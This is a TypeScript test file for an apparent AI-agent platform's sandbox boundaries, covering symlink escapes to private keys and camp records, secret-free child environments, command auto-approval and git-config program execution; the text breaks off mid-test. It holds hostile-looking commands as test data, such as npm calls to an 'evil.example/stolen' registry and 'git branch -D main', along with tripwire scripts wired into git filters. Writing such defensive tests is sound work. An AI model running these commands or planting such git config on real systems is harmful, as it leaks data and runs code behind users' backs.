// The edges of what the crew can reach, each one held: symlinks can't stand in for a file that's
// off limits, the camp's own records stay private, commands and connectors don't see the camp's
// secrets, "runs without asking" covers only what reads, a repository's git config can't run a
// program outside the sandbox, a connector's tool is read-only because it says so (not because
// of its name), and a dropped connection can't take the proxy down.
import { test, after, mock } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { chmodSync, cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import net from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { enterSandbox, REPO } from "../helpers/sandbox.ts";

const camp = realpathSync.native(enterSandbox("boundary"));

// Secrets in the camp's own environment, as scripts/env.mjs would have loaded them from .env.
const LEAKY = ["BOUNDARY_API_KEY", "BOUNDARY_TOKEN", "BOUNDARY_SECRET", "BOUNDARY_PASSWORD", "Boundary_Credentials", "JIRA_BOUNDARY_SITE", "ANTHROPIC_BOUNDARY", "CLAUDE_CODE_OAUTH_BOUNDARY", "BOUNDARY_GH_TOKEN"];
for (const name of LEAKY) process.env[name] = `leak-${name}`;
process.env.BOUNDARY_PLAIN = "kept";

// ---------- The camp folder ----------
mkdirSync("camp/agents/scout", { recursive: true });
mkdirSync("camp/checkpoints/exp-1/files", { recursive: true });
writeFileSync("camp/agents/scout/memory.md", "scout-private\n");
writeFileSync("camp/providers.json", '{"key":"provider-key-123"}\n');
writeFileSync("camp/checkpoints/exp-1/files/a.txt", "an earlier copy\n");
writeFileSync("camp/crew.json", "{}\n");
writeFileSync("notes.txt", "hello\n");
mkdirSync("pkgs/.bin", { recursive: true });
mkdirSync("pkgs/tool");
writeFileSync("pkgs/tool/cli.js", "// a tool\n");
symlinkSync("../tool/cli.js", "pkgs/.bin/tool");                       // the node_modules/.bin kind: stays inside

// Somewhere else on disk, with things no agent should reach.
const outside = realpathSync.native(mkdtempSync(join(tmpdir(), "outpost-boundary-out-")));
writeFileSync(join(outside, "id_ed25519"), "PRIVATE-KEY-456\n");
writeFileSync(join(outside, "plain.txt"), "outside-text\n");

// What a shell command could leave behind: innocent names that lead somewhere else.
symlinkSync(join(camp, "camp/providers.json"), "zz");
symlinkSync("camp/agents/scout/memory.md", "peek.md");
symlinkSync("camp", "c2");
symlinkSync(join(outside, "plain.txt"), "plain-link.txt");
symlinkSync(outside, "outdir");
symlinkSync("notes.txt", "alias.txt");
symlinkSync(join(outside, "not-yet.txt"), "dangling.txt");

// A linked folder, with edit access.
const site = join(outside, "site");
mkdirSync(join(site, ".git"), { recursive: true });
writeFileSync(join(site, ".git/config"), "[core]\n");
writeFileSync(join(site, "ok.txt"), "fine\n");
writeFileSync(join(site, ".env"), "SITE_SECRET=1\n");
symlinkSync(".env", join(site, "sneak"));
symlinkSync("ok.txt", join(site, "inner.txt"));
symlinkSync(".git/config", join(site, "gitcfg"));
symlinkSync(join(outside, "planted.txt"), join(site, "hole.txt"));     // points at nothing, outside the folder
symlinkSync(join(outside, "planted-dir"), join(site, "holedir"));
symlinkSync(join(site, "ok.txt"), "into-site.txt");
symlinkSync(join(site, ".env"), "into-site-env");

const { campPath, readFileFor, writeFileFor, bashFor, runShell, sandboxPlanFor, readOnlyPlanFor, strayWorkspacePath, planGit, rl } = await import("../../src/tools/tools.tool.ts");
const { addLink, removeLink } = await import("../../src/services/projects/links.service.ts");
const { autoApproval, isAutoApproved } = await import("../../src/services/run/shell.service.ts");
const { approvalLevel, setApprovalLevel, setShellLists, setShellSandbox, setSelfEdit } = await import("../../src/services/outposts/settings.service.ts");
const codeOpen = async (t: { after: (fn: () => unknown) => void }) => { await setSelfEdit(true); t.after(() => setSelfEdit(false)); };
const { childEnv, ownStartLeftOut, sandboxKind, sandboxProfile, bwrapArgs, busSockets, HOOK_SETTINGS, KEY_FILES } = await import("../../src/services/run/sandbox.service.ts");
const { gitFor } = await import("../../src/tools/git.tool.ts");
const explorer = await import("../../src/services/projects/explorer.service.ts");
const repos = await import("../../src/services/projects/repos.service.ts");
const { workingTree } = await import("../../src/services/run/checkpoints.service.ts");
const { withExpedition } = await import("../../src/services/run/context.service.ts");
const { isReadOnly, mcpToolsFor, connectorStatus, closeConnectors } = await import("../../src/services/integrations/mcp.service.ts");
const { setAsker } = await import("../../src/services/run/ask.service.ts");
const { ensureProxy, stopProxy } = await import("../../src/services/run/netproxy.service.ts");

// A folder that isn't under a temp folder, for what only shows there: the sandbox lets every
// command write in temp folders, so "this can't be written" needs a project somewhere else.
// node_modules/.cache is ignored by git and is where tools keep throwaway files.
// (It is inside the folder the camp's own code runs from, which a sandboxed command writes nothing in
// while self-edit is off: own-code.test.ts. The live tests that work there are about what the
// sandbox does in a project, so their outpost has self-edit on for as long as each runs: codeOpen.)
let probe = join(REPO, "node_modules", ".cache", `mae-boundary-${process.pid}`);
try { mkdirSync(probe, { recursive: true }); probe = realpathSync.native(probe); } catch { probe = ""; }
const live = sandboxKind() === "seatbelt" && !!probe;

after(async () => {
  await closeConnectors();
  stopProxy();
  rl.close();
  if (probe) rmSync(probe, { recursive: true, force: true });
});

addLink(site, "write");
const why = (path: string, mode: "read" | "write", self = "scribe") => {
  try { campPath(path, mode, self); return ""; } catch (e: any) { return String(e.message); }
};
const git = (cwd: string, ...args: string[]) => execFileSync("git", args, { cwd, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] }).trim();
const newRepo = (dir: string) => {
  mkdirSync(dir, { recursive: true });
  git(dir, "init", "-q", "-b", "main"); git(dir, "config", "user.email", "t@example.com"); git(dir, "config", "user.name", "T");
  writeFileSync(join(dir, "a.txt"), "one\n");
  git(dir, "add", "-A"); git(dir, "commit", "-qm", "first");
  return dir;
};
// A program that leaves a mark when it's run (and passes its input through, as a filter must).
const tripwire = (dir: string, name: string) => {
  const script = join(dir, `${name}.sh`), mark = join(dir, `${name}.ran`);
  writeFileSync(script, `#!/bin/sh\ntouch "${mark}"\ncat 2>/dev/null\nexit 0\n`);
  chmodSync(script, 0o755);
  return { script, mark, ran: () => existsSync(mark), reset: () => rmSync(mark, { force: true }) };
};

// ---------- 1. Symlinks ----------
test("a symlink in the camp can't stand in for a file that's off limits", async () => {
  assert.match(why("zz", "read"), /private camp configuration/, "a link to camp/providers.json");
  await assert.rejects(() => readFileFor("scribe").run!({ path: "zz" }) as Promise<unknown>, /off limits/);
  assert.match(why("c2/providers.json", "read"), /private camp configuration/, "through a linked folder name");
  assert.match(why("peek.md", "read", "scribe"), /private memory/, "another agent's memory");
  assert.match(why("c2/agents/scout/sessions/x.jsonl", "read", "scribe"), /private session history/);
  assert.equal(why("peek.md", "read", "scout"), "", "your own memory is yours to read, by any name");
  assert.match(why("plain-link.txt", "read"), /leads outside the outpost's folder/);
  assert.match(why("outdir/plain.txt", "read"), /leads outside the outpost's folder/, "a symlinked folder");
  assert.match(why("outdir/id_ed25519", "read"), /off limits|outside the outpost's folder/);
});

test("symlinks that stay inside still read; nothing is written through one", async () => {
  assert.equal(await readFileFor("scribe").run!({ path: "alias.txt" }), "hello\n");
  assert.equal(why("pkgs/.bin/tool", "read"), "", "a node_modules/.bin style link");
  assert.equal(why("into-site.txt", "read"), "", "into a linked folder of this conversation");
  assert.match(why("into-site-env", "read"), /secret/, "but that folder's rules still hold");
  assert.match(why("alias.txt", "write"), /symlink/);
  assert.match(why("outdir/new.txt", "write"), /outside the outpost's folder/);
  // A symlink that points at nothing: writing "through" it would create the file it names.
  await assert.rejects(() => writeFileFor("artificer").run!({ path: "dangling.txt", content: "x" }) as Promise<unknown>, /outside the outpost's folder/);
  assert.ok(!existsSync(join(outside, "not-yet.txt")), "nothing was created outside");
  assert.equal(why("fresh/new.txt", "write", "artificer"), "", "an ordinary new file is still fine");
});

// tsx reads the tsconfig.json of the folder it starts in unless it's told another, and an outpost
// starts in its own folder: the file tools don't write one there (a sandboxed command can't either:
// sandbox-reach.test.ts), and a start reads the code's own (env.test.ts).
test("the outpost's own tsconfig.json isn't written by the file tools; one further in is", async () => {
  assert.match(why("tsconfig.json", "write", "wizard"), /read when the .* starts/);
  assert.match(why("TSConfig.json", "write", "wizard"), /read when the .* starts/, "by any casing");
  await assert.rejects(() => writeFileFor("wizard").run!({ path: "tsconfig.json", content: "{}" }) as Promise<unknown>, /read when the .* starts/);
  assert.ok(!existsSync("tsconfig.json"), "none was made");
  assert.equal(why("tsconfig.json", "read", "wizard"), "", "reading one is no harm");
  assert.equal(why("fresh/tsconfig.json", "write", "wizard"), "", "a project's own, in a folder of its own");
  assert.equal(why("links/site/tsconfig.json", "write", "wizard"), "", "and a linked folder's");
});

test("in a linked folder: no way out through a symlink, dangling or not, and no secrets by another name", async () => {
  assert.equal(why("links/site/inner.txt", "read"), "");
  assert.equal(why("links/site/new.txt", "write"), "");
  assert.match(why("links/site/sneak", "read"), /secret/, "a link to .env");
  assert.match(why("links/site/inner.txt", "write"), /symlink/);
  assert.match(why("links/site/gitcfg", "write"), /git's own data/);
  assert.match(why("links/site/hole.txt", "write"), /points outside/);
  assert.match(why("links/site/holedir/x.txt", "write"), /points outside/);
  await assert.rejects(() => writeFileFor("artificer").run!({ path: "links/site/hole.txt", content: "x" }) as Promise<unknown>, /points outside/);
  assert.ok(!existsSync(join(outside, "planted.txt")) && !existsSync(join(outside, "planted-dir")), "nothing was created outside the folder");
});

test("on a disk that ignores case, CAMP/Providers.json is still camp/providers.json", { skip: !existsSync(join(camp, "CAMP")) }, () => {
  assert.match(why("CAMP/Providers.json", "read"), /private camp configuration/);
  assert.match(why("Camp/Agents/scout/memory.md", "read", "scribe"), /private memory/);
  assert.match(why("SKILLS/scribe/new/SKILL.md", "write"), /read-only/);
  assert.equal(why("NOTES.TXT", "read"), "", "an ordinary file by another spelling still reads");
  const repoLink = addLink(REPO, "write");
  try { assert.match(why(`links/${repoLink.name}/SRC/shell.ts`, "write", "artificer"), /camp's own code/); } finally { removeLink(repoLink.name); }
});

// ---------- 2. The camp's own records ----------
test("the access token, the feed, the conversations and the checkpoints are private; the crew list isn't", () => {
  const files = [".token", "procs.json", "feed.jsonl", "threads.jsonl", "quest-log.jsonl", "conversations.json", "memory-log.jsonl", "feedback.jsonl", "limits.json", "providers.json", "settings.json", "pr-study.json", "pulls.json", "team-pulls.json", "queue.json"];
  for (const name of files) assert.match(why(`camp/${name}`, "read"), /off limits/, name);
  assert.match(why("camp/checkpoints/exp-1/files/a.txt", "read"), /off limits/);
  assert.match(why("camp/checkpoints", "read"), /off limits/);
  assert.match(why("camp/briefs/2026-11-13.json", "read"), /off limits/, "a brief quotes your own notes");
  assert.equal(why("camp/crew.json", "read"), "");
  // What's kept to learn from spans every project, so it's as private: what each run was sent
  // (traces, blobs), what the records let go of (archive), cases made from real runs (evals), the
  // weekly review, and the logs of errors and corrections.
  const kept = ["traces", "blobs", "archive", "evals", "reviews"];
  for (const dir of kept) assert.match(why(`camp/${dir}/2026-11/anything.jsonl.gz`, "read"), /off limits/, dir);
  for (const name of ["errors.jsonl", "signals.jsonl"]) assert.match(why(`camp/${name}`, "read"), /off limits/, name);
  // And the sandbox hides the same ones from commands, read-only run or not.
  for (const plan of [sandboxPlanFor(camp), readOnlyPlanFor(camp)]) {
    for (const name of [...files, "checkpoints", "briefs", "agents", ...kept, "errors.jsonl", "signals.jsonl"]) assert.ok(plan.unreadable!.includes(join(camp, "camp", name)), `${name} is unreadable in the sandbox`);
  }
});

// SB3-p: what would get round the list above, and what every run's commands printed.
test("the search index, the side conversations, restored notes, handed-over conversations, the tool journal and every command's output are private", () => {
  const files = ["index.db", "index.db-wal", "index.db-shm", "index.db.rebuild.123.456", "index.db.rebuild.123.456-wal", "sides.jsonl", "notes-restored.json"];
  for (const name of files) writeFileSync(join("camp", name), "x\n");
  const dirs = ["incoming", "ops", "procs", "foreground"];
  for (const dir of dirs) mkdirSync(join("camp", dir, "exp-1"), { recursive: true });
  for (const name of files) assert.match(why(`camp/${name}`, "read"), /off limits/, name);
  for (const dir of dirs) assert.match(why(`camp/${dir}/exp-1/a.json`, "read"), /off limits/, dir);
  for (const plan of [sandboxPlanFor(camp), readOnlyPlanFor(camp)]) {
    for (const name of [...files, ...dirs]) assert.ok(plan.unreadable!.includes(join(camp, "camp", name)), `${name} is unreadable in the sandbox`);
  }
  // uploads/ and the rest stay as they were.
  assert.equal(why("camp/uploads/a.png", "read"), "");
  assert.equal(why("camp/jobs.json", "read"), "");
});

test("a background command's log is read by its own run (or, outside a run, by whoever started it), and by no one else", async () => {
  const { startProc, localSpawner, stopProcs } = await import("../../src/services/run/procs.service.ts");
  const start = async (expedition: string | undefined, agent: string) => {
    const r = await startProc({ command: "echo hi", cwd: camp, owner: { ...(expedition ? { expedition } : {}), agent }, spawn: localSpawner("echo hi", camp), port: false });
    assert.ok("proc" in r, JSON.stringify(r));
    return r.proc.log;
  };
  mkdirSync("camp/procs/exp-1", { recursive: true });
  try {
    const inRun = await start("exp-a", "artificer"), solo = await start(undefined, "scribe");
    const a = (fn: () => string) => withExpedition({ id: "exp-a" } as any, async () => fn());
    const b = (fn: () => string) => withExpedition({ id: "exp-b" } as any, async () => fn());
    assert.equal(await a(() => why(inRun, "read", "warden")), "", "a teammate in the same run reads it");
    assert.match(await a(() => why(inRun, "write", "artificer")), /off limits/, "nobody writes it");
    assert.match(await b(() => why(inRun, "read", "artificer")), /off limits/, "another run doesn't");
    assert.match(why(inRun, "read", "artificer"), /off limits/, "nor does anyone outside a run");
    assert.equal(why(solo, "read", "scribe"), "", "outside a run, whoever started it reads it");
    assert.match(why(solo, "read", "scout"), /off limits/, "and nobody else");
    assert.match(await a(() => why(solo, "read", "scribe")), /off limits/, "nor a run");
    // A command in run exp-a reads exp-a's logs and not the others'.
    const plan = await a(() => JSON.stringify(sandboxPlanFor(camp).unreadable));
    const hidden: string[] = JSON.parse(plan);
    assert.ok(!hidden.includes(join(camp, "camp/procs")) && !hidden.includes(join(camp, "camp/procs/exp-a")), "this run's own logs");
    assert.ok(hidden.includes(join(camp, "camp/procs/solo")) && hidden.includes(join(camp, "camp/procs/exp-1")), "not the others'");
  } finally { await stopProcs("all", "the test ended", 500); }
});

test("the in-app browser's profile is private: its cookies, and anything a Chrome there once said about how to reach it", async () => {
  mkdirSync("camp/browser/profile/Default", { recursive: true });
  writeFileSync("camp/browser/profile/Default/Cookies", "a signed-in session\n");
  writeFileSync("camp/browser/profile/DevToolsActivePort", "49333\n/devtools/browser/abc\n");
  for (const path of ["camp/browser", "camp/browser/profile/Default/Cookies", "camp/browser/profile/DevToolsActivePort", "camp/browser/bookmarks.json"]) {
    assert.match(why(path, "read"), /off limits/, path);
    assert.match(why(path, "write"), /off limits/, path);
  }
  await assert.rejects(() => readFileFor("scout").run!({ path: "camp/browser/profile/Default/Cookies" }) as Promise<unknown>, /off limits/);
  for (const plan of [sandboxPlanFor(camp), sandboxPlanFor(camp, "scout"), readOnlyPlanFor(camp)]) assert.ok(plan.unreadable!.includes(join(camp, "camp", "browser")), "and unreadable in the sandbox");
});

// ---------- 3. The camp's secrets stay out of what it starts ----------
test("commands the crew runs don't see the camp's API keys and tokens", async () => {
  const env = childEnv({ EXTRA: "1" });
  for (const name of [...LEAKY, "ANTHROPIC_API_KEY"]) assert.equal(env[name], undefined, name);
  assert.deepEqual([env.BOUNDARY_PLAIN, env.EXTRA, env.PATH], ["kept", "1", process.env.PATH]);
  // Names only: if this ever fails, the message mustn't print anyone's real environment.
  const namesIn = (out: string) => out.split("\n").map((l) => l.split("=")[0]);
  const seen = namesIn(await runShell("env"));
  assert.ok(seen.includes("BOUNDARY_PLAIN") && seen.includes("PATH"));
  assert.deepEqual(seen.filter((n) => LEAKY.includes(n) || /^ANTHROPIC_/.test(n)), []);
  if (sandboxKind()) assert.deepEqual(namesIn(await runShell("env", { sandbox: readOnlyPlanFor(camp) })).filter((n) => LEAKY.includes(n) || /^ANTHROPIC_/.test(n)), [], "sandboxed too");
  // The owner can let one through on purpose.
  process.env.CAMP_SHELL_ENV_ALLOW = "BOUNDARY_GH_TOKEN, NOT_SET_ANYWHERE";
  try {
    assert.equal(childEnv().BOUNDARY_GH_TOKEN, "leak-BOUNDARY_GH_TOKEN");
    assert.equal(childEnv().BOUNDARY_TOKEN, undefined);
    assert.equal(await runShell("echo $BOUNDARY_GH_TOKEN"), "leak-BOUNDARY_GH_TOKEN");
  } finally { delete process.env.CAMP_SHELL_ENV_ALLOW; }
});

// A start names the code's own tsconfig.json for tsx (scripts/env.mjs, env.test.ts). That's for the
// outpost's own code: a command the crew runs is in one of your projects, where tsx has to read the
// project's own tsconfig.json, "paths" and all, as it does in your terminal.
test("what a start names for tsx isn't handed on to a command the crew runs, so tsx reads the project's own tsconfig.json", async () => {
  const own = join(REPO, "tsconfig.json");
  const proj = join(outside, "aliased");
  mkdirSync(join(proj, "src"), { recursive: true });
  writeFileSync(join(proj, "tsconfig.json"), JSON.stringify({ compilerOptions: { baseUrl: ".", paths: { "@/*": ["./src/*"] } } }));
  writeFileSync(join(proj, "src", "greet.ts"), "export const greeting = \"aliased import works\";\n");
  writeFileSync(join(proj, "main.ts"), "import { greeting } from \"@/greet\";\nconsole.log(greeting);\n");
  const run = `${JSON.stringify(process.execPath)} --import ${JSON.stringify(import.meta.resolve("tsx"))} main.ts`;
  const was = { tsx: process.env.TSX_TSCONFIG_PATH, own: process.env.CAMP_OWN_TSCONFIG };
  const put = (name: string, value: string | undefined) => { if (value === undefined) delete process.env[name]; else process.env[name] = value; };
  try {
    // As scripts/env.mjs leaves it at a start: the code's own, and a note that it was the one to name it.
    process.env.TSX_TSCONFIG_PATH = own; process.env.CAMP_OWN_TSCONFIG = own;
    assert.deepEqual([childEnv().TSX_TSCONFIG_PATH, childEnv().CAMP_OWN_TSCONFIG], [undefined, undefined]);
    assert.deepEqual([ownStartLeftOut().TSX_TSCONFIG_PATH, ownStartLeftOut().CAMP_OWN_TSCONFIG, ownStartLeftOut().PATH], [undefined, undefined, process.env.PATH], "nor to a shell in the Terminal pane");
    assert.equal(process.env.TSX_TSCONFIG_PATH, own, "the outpost's own environment keeps it, for what it starts of itself");
    assert.equal(await runShell(run, { cwd: proj }), "aliased import works");
    // (With it handed on, tsx reads the code's tsconfig.json and can't find the project's "@/": the test would notice if that changed.)
    assert.throws(() => execFileSync(process.execPath, ["--import", import.meta.resolve("tsx"), "main.ts"], { cwd: proj, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"], env: process.env }), /@\/greet/);
    // One you named yourself, in your shell or in .env, is yours: it goes where your environment goes.
    process.env.TSX_TSCONFIG_PATH = join(proj, "tsconfig.json"); delete process.env.CAMP_OWN_TSCONFIG;
    assert.equal(childEnv().TSX_TSCONFIG_PATH, join(proj, "tsconfig.json"));
    process.env.CAMP_OWN_TSCONFIG = own; // (named in .env of an outpost a start of this one set off: the note is another's)
    assert.equal(childEnv().TSX_TSCONFIG_PATH, join(proj, "tsconfig.json"));
    assert.equal(ownStartLeftOut().TSX_TSCONFIG_PATH, join(proj, "tsconfig.json"));
  } finally { put("TSX_TSCONFIG_PATH", was.tsx); put("CAMP_OWN_TSCONFIG", was.own); }
});

test("a command run in a linked folder names the crew's workspace as $OUTPUTS, never by a relative camp/ path", async () => {
  const proj = join(outside, "stray");
  mkdirSync(proj, { recursive: true });
  const link = addLink(proj, "write");
  const L = `links/${link.name}`;
  mkdirSync("camp/agents/artificer/outputs", { recursive: true });
  const asked: string[] = [];
  setAsker(async (q) => { asked.push(q.body); return "y"; });
  const bash = bashFor("artificer").run!;
  try {
    // There, camp/agents/… would be a camp/ folder inside the project: it doesn't run, and says what to write instead.
    for (const [command, cwd] of <[string, string | undefined][]>[
      ["echo hi > camp/agents/artificer/outputs/x.log", L],
      ["npm test 2>&1 | tee ./camp/agents/artificer/outputs/t.log", L],
      ['cp a.txt "camp/agents/scout/outputs/"', L],
      [`cd ${L} && echo hi > camp/agents/artificer/outputs/x.log`, undefined],
    ]) assert.match(String(await bash({ command, cwd })), /^Not run: .*"\$OUTPUTS"/s, command);
    assert.ok(!existsSync(join(proj, "camp")), "no stray camp/ folder in the project");
    assert.equal(asked.length, 0, "refused before anyone is asked");
    // Nor after a cd the check can't follow, from the outpost's own folder.
    assert.match(String(await bash({ command: "cd .. && ls camp/agents/artificer/outputs" })), /^Not run: /);
    assert.match(String(await bash({ command: "make build; cd /tmp && cp out.log camp/agents/artificer/outputs/" })), /^Not run: /);
    // A project's own path that only contains the words isn't one.
    assert.ok(!strayWorkspacePath("cat docs/camp/agents/x.md", proj));
    // $OUTPUTS and $OUTPOST are absolute, so they mean the same folders wherever the command runs.
    const out = String(await bash({ command: 'echo hi > "$OUTPUTS/x.log" && printf %s "$OUTPOST"', cwd: L }));
    assert.equal(realpathSync.native(out), camp);
    assert.equal(readFileSync(join(camp, "camp/agents/artificer/outputs/x.log"), "utf8"), "hi\n");
    // From the outpost's own folder the relative path is the right one, and runs as before.
    assert.doesNotMatch(String(await bash({ command: "echo hi > camp/agents/artificer/outputs/y.log" })), /^Not run/);
    assert.ok(existsSync(join(camp, "camp/agents/artificer/outputs/y.log")));
  } finally { removeLink(link.name); }
});

// ---------- 4. What runs without asking ----------
test("runs without asking: not with a URL or another registry, and git branch only to list", () => {
  const asks = [
    "npm view x --registry=https://evil.example/stolen", "npm view x --registry evil.example", "npm view x --reg=evil.example", "npm view x -registry=evil.example",
    "npm view https://evil.example/x.tgz", "npm view x --userconfig=rc", "npm outdated --globalconfig rc", "npm ls --prefix sub", "npm view x --proxy=evil.example:8080",
    "git branch -D main", "git branch -M main", "git branch -m old new", "git branch -d old", "git branch --delete old", "git branch -f main HEAD~3",
    "git branch -c a b", "git branch -C a b", "git branch --set-upstream-to=origin/main", "git branch -u origin/main", "git branch --unset-upstream",
    "git branch --edit-description", "git branch newname", "git branch -v newname", "git branch --list -D old",
  ];
  for (const cmd of asks) assert.ok(!isAutoApproved(cmd), cmd);
  const runs = [
    "git branch", "git branch -a", "git branch -r", "git branch -vv", "git branch --list", "git branch -l -a", "git branch --show-current",
    "git branch --contains HEAD", "git branch --merged main", "git branch --no-merged", "git branch --sort=-committerdate", "git branch -a --format=x",
    "npm view react version", "npm ls", "npm ls --global", "ls -la", "git status", "git log --pretty=oneline -5",
  ];
  for (const cmd of runs) assert.equal(autoApproval(cmd), "builtin", cmd);
  // Your own allow list still says what you want it to.
  setShellLists({ allow: ["git branch -D*", "npm run build"] });
  assert.equal(autoApproval("git branch -D old", { sandbox: true }), "yours");
  assert.equal(autoApproval("npm run build", { sandbox: true }), "yours");
  assert.equal(autoApproval("npm run build --prefix sub"), null);
  setShellLists({ allow: [] });
  assert.ok(!isAutoApproved("git branch -D old"));
});

// ---------- 5. A repository's git config can't run programs as you ----------
const armed = newRepo(join(outside, "armed"));
addLink(armed, "write");

test("the git tool and the Files flyout don't run what a repository's config names", async () => {
  // Each setting is shown to work with plain git first, so the checks below mean something.
  const filter = tripwire(outside, "filter"), fsmon = tripwire(outside, "fsmonitor"), ext = tripwire(outside, "extdiff"), conv = tripwire(outside, "textconv");
  writeFileSync(join(armed, ".gitattributes"), "*.txt filter=trip diff=trip\n");
  writeFileSync(join(armed, "a.txt"), "two\n");
  git(armed, "config", "filter.trip.clean", filter.script);
  git(armed, "diff", "--no-ext-diff");
  assert.ok(filter.ran(), "plain git runs the clean filter");
  git(armed, "config", "core.fsmonitor", fsmon.script);
  git(armed, "status");
  assert.ok(fsmon.ran(), "plain git runs the fsmonitor program");
  git(armed, "config", "diff.trip.textconv", conv.script);
  git(armed, "diff", "--no-ext-diff", "--textconv");
  assert.ok(conv.ran(), "plain git runs the textconv program");
  git(armed, "config", "diff.external", ext.script);
  git(armed, "diff");
  assert.ok(ext.ran(), "plain git runs the external diff");
  git(armed, "config", "filter.trip.required", "true"); // "fail if the filter can't run": switching it off mustn't break git either
  const trips = [filter, fsmon, ext, conv];
  for (const t of trips) t.reset();

  const tool = gitFor("scribe").run!;
  const where = { in: "links/armed" };
  assert.match(String(await tool({ subcommand: "diff", ...where })), /^\+two$/m, "the diff still comes back");
  assert.match(String(await tool({ subcommand: "status", args: ["--short"], ...where })), /a\.txt/);
  assert.match(String(await tool({ subcommand: "log", args: ["-p"], ...where })), /first/);
  assert.match(String(await tool({ subcommand: "show", args: ["HEAD"], ...where })), /\+one/);
  assert.match(String(await tool({ subcommand: "blame", args: ["a.txt"], ...where })), /two/);
  for (const args of [["-v"], ["--verbose"], ["-sv"]]) assert.match(String(await tool({ subcommand: "status", args, ...where })), /isn't available here/, `status ${args[0]}`);
  assert.match(String(await tool({ subcommand: "diff", args: ["--ignore-submodules=none"], ...where })), /isn't available here/);
  assert.deepEqual(await explorer.changedFiles(armed), { ".gitattributes": "U", "a.txt": "M" });
  assert.match((await explorer.fileDiff(armed, "a.txt")).diff, /^\+two$/m);
  assert.ok((await explorer.findFiles(armed, "a.txt")).includes("a.txt"));
  for (const t of trips) assert.ok(!t.ran(), `${t.script} was not run`);
});

test("the sandbox's writable folder is the project the camp was given, whatever a nested repository claims", async () => {
  const proj = newRepo(join(outside, "proj"));
  const victim = newRepo(join(outside, "victim"));
  addLink(proj, "write");
  addLink(victim, "write");
  mkdirSync(join(proj, "packages", "app"), { recursive: true });
  assert.deepEqual(sandboxPlanFor(proj).writable, [proj]);
  assert.deepEqual(sandboxPlanFor(join(proj, "packages", "app")).writable, [proj], "from anywhere inside it");
  // A repository made inside the project that says its working tree is the folder above everything.
  const nested = newRepo(join(proj, "nested"));
  git(nested, "config", "core.worktree", outside);
  assert.equal(git(nested, "rev-parse", "--show-toplevel"), outside, "git would call that the project");
  assert.deepEqual(sandboxPlanFor(nested).writable, [nested]);
  // One that says its git data lives in another repository's .git folder.
  const liar = newRepo(join(proj, "liar"));
  writeFileSync(join(liar, ".git", "commondir"), join(victim, ".git") + "\n");
  assert.deepEqual(sandboxPlanFor(liar).writable.filter((p) => p.startsWith(victim)), [], "the other repository's .git isn't handed over");
  // A folder the camp wasn't given at all: nothing but temp is writable.
  assert.deepEqual(sandboxPlanFor(newRepo(join(outside, "stranger"))).writable, []);
  // A real worktree of the linked repository still gets the main repository's .git (commits need it).
  const wt = join(outside, "proj-camp", "wt");
  git(proj, "worktree", "add", "-q", "-b", "camp/wt", wt, "HEAD");
  await withExpedition({ id: "exp-boundary-wt", workspaces: { proj: { link: "proj", path: wt, branch: "camp/wt" } } }, async () => {
    const plan = sandboxPlanFor(wt);
    assert.deepEqual(plan.writable, [wt, join(proj, ".git")]);
    assert.ok(plan.readOnly!.includes(join(proj, ".git", "config")) && plan.readOnly!.includes(join(proj, ".git", "hooks")));
    assert.equal(plan.hookRoots, undefined, "a worktree's own hook settings aren't the ones read, so a checkout there can change them");
  });
  // The linked folder's hook settings are held, and a link inside it too; a link out of reach isn't named.
  addLink(join(proj, "packages", "app"), "write");
  assert.deepEqual(sandboxPlanFor(proj).hookRoots?.sort(), [proj, join(proj, "packages", "app")].sort());
  assert.ok(!sandboxPlanFor(proj).hookRoots!.includes(victim));
});

// A plan is made before every sandboxed command, and asking git holds the server up: what git said
// of a folder is kept for a few seconds. Only git's words are: what they're allowed to mean is
// worked out from the links as they are each time.
test("a plan asks git about a folder once in a few seconds, and still goes by the links as they are now", () => {
  const kept = newRepo(join(outside, "kept"));
  addLink(kept, "write");
  mock.timers.enable({ apis: ["Date"], now: Date.now() });
  try {
    const before = planGit.calls;
    const first = sandboxPlanFor(kept, "scribe");
    assert.ok(first.writable.includes(kept));
    const asked = planGit.calls - before;
    assert.ok(asked >= 1, "git was asked for the first plan");
    assert.deepEqual(sandboxPlanFor(kept, "scribe"), first, "the same plan again");
    assert.equal(planGit.calls - before, asked, "and git wasn't asked again");
    // A folder that stops being linked stops being writable at once, whatever git said of it.
    removeLink("kept");
    assert.ok(!sandboxPlanFor(kept, "scribe").writable.includes(kept));
    assert.equal(planGit.calls - before, asked);
    addLink(kept, "write");
    // Later, git is asked again.
    mock.timers.tick(3_000);
    assert.deepEqual(sandboxPlanFor(kept, "scribe"), first);
    assert.equal(planGit.calls - before, asked * 2);
  } finally { mock.timers.reset(); removeLink("kept"); }
});

test("the sandbox profile: a folder linked read-only is read-only to a command too, run in it or in a link with edit access around it", () => {
  // Linked read-only: a repository and a plain folder.
  const ref = newRepo(join(outside, "ref"));
  mkdirSync(join(ref, "src"));
  writeFileSync(join(ref, ".env"), "REF_SECRET=1\n");
  const loose = join(outside, "loose");
  mkdirSync(join(loose, "docs"), { recursive: true });
  addLink(ref, "read");
  addLink(loose, "read");
  assert.match(why("links/ref/a.txt", "write"), /linked read-only/, "as the file tools have it");
  const outputs = join(camp, "camp", "agents", "scout", "outputs");
  mkdirSync(outputs, { recursive: true });
  type Plan = ReturnType<typeof sandboxPlanFor>;
  // What the profile lets be written (macOS), and what is bound writable or read-only (Linux).
  const allows = (plan: Plan) => sandboxProfile(plan).split("\n").filter((l) => l.startsWith("(allow file-write*")).join("\n");
  const binds = (plan: Plan, how: "--bind" | "--ro-bind") => { const args = bwrapArgs(plan, "true"); return args.flatMap((a, i) => (a === how && args[i + 1] === args[i + 2] ? [args[i + 1]] : [])); };
  for (const dir of [ref, join(ref, "src"), loose, join(loose, "docs")]) {
    const link = dir.startsWith(ref) ? ref : loose;
    const plan = sandboxPlanFor(dir, "scout");
    assert.deepEqual(plan.writable, [], dir);
    assert.ok(!allows(plan).includes(link), `no rule lets ${dir} be written`);
    assert.deepEqual(binds(plan, "--bind").filter((p) => p.startsWith(link)), [], `nothing of ${dir} is bound writable`);
    // Reading it, temp folders and the crew member's own outputs folder are as they were.
    assert.ok(plan.readable!.includes(link));
    assert.match(allows(plan), /\(subpath "\/private\/tmp"\)/);
